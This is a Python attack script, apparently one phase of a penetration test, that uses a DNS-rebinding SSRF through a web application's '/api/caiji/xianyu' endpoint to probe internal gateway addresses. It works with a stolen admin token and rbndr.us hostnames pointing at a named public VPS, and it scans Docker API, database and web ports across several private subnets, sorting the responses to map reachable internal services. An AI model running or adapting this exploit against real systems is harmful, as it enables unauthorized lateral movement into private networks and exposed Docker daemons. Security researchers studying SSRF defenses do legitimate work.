#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""phase20b: DNS-rebinding SSRF lateral probe of RFC1918 gateways (docker0 / common LAN gateways)."""
import json, os, sys, time, threading
from concurrent.futures import ThreadPoolExecutor
HERE = os.path.dirname(os.path.abspath(__file__)); ROOT = os.path.dirname(HERE)
sys.path.insert(0, os.path.join(ROOT, "phase4"))
from bbr_client import send, jbody
P = "http://127.0.0.1:7897"
T = open(os.path.join(ROOT, "phase15", "admin_token.txt"), encoding="utf-8").read().strip()
PUB_HEX = "68f89c4b"  # VPS 104.248.156.75 (probe returns HTTP 418 on :80)
IPS = [("172.17.0.1", "ac110001"), ("172.18.0.1", "ac120001"),
       ("10.0.0.1", "0a000001"), ("192.168.1.1", "c0a80101")]
PORTS = [2375, 2376, 3000, 3306, 80, 443, 8080, 9000]
MAX_ATTEMPTS = 9

OUT = os.path.join(HERE, "evidence", "p20b_lateral_rebind.json")
lock = threading.Lock()
results = []


def classify(j, ip, port):
    msg = ((j or {}).get("msg") or "")
    if "不允许访问" in msg:
        return "blocked_precheck", msg
    if "状态码 418" in msg:
        return "vps_leg_418", msg
    if "ECONNREFUSED" in msg:
        return ("internal_closed" if ip in msg else "public_closed"), msg
    if "Parse Error" in msg or "Expected HTTP" in msg:
        return "internal_nonhttp", msg
    if "状态码" in msg:
        code = None
        try:
            code = int(msg.split("状态码")[1].strip().split()[0])
        except Exception:
            pass
        return "internal_http_%s" % code, msg
    if (j or {}).get("code") == 0:
        return "internal_http_200", msg
    if "network timeout" in msg:
        return "timeout", msg
    if "redirect" in msg.lower() or "3" in msg[:3]:
        return "other", msg
    return "other", msg


def probe(ip, hexip, port):
    host = "%s.%s.rbndr.us" % (hexip, PUB_HEX)
    url = "http://%s:%d/" % (host, port)
    events = []
    verdict = None
    for i in range(MAX_ATTEMPTS):
        t0 = time.time()
        try:
            r = send("POST", "/api/caiji/xianyu", token=T, json_body={"url": url}, proxy=P, timeout=35)
            j = jbody(r, 500)
            ms = r.get("ms")
        except Exception as e:
            j = {"err": str(e)}; ms = int((time.time() - t0) * 1000)
        cls, msg = classify(j, ip, port)
        events.append({"i": i, "ms": ms, "cls": cls, "msg": (msg or "")[:160]})
        print(ip, port, i, ms, cls, (msg or "")[:90], flush=True)
        if cls.startswith("internal_"):
            verdict = cls
            break
        time.sleep(0.15)
    rec = {"ip": ip, "port": port, "host": host, "verdict": verdict or "inconclusive", "events": events}
    with lock:
        results.append(rec)
        json.dump(results, open(OUT, "w", encoding="utf-8"), ensure_ascii=False, indent=1)
    return rec


def one(args):
    return probe(*args)


jobs = [(ip, hx, port) for ip, hx in IPS for port in PORTS]
with ThreadPoolExecutor(max_workers=4) as ex:
    list(ex.map(one, jobs))
print("saved", OUT, flush=True)
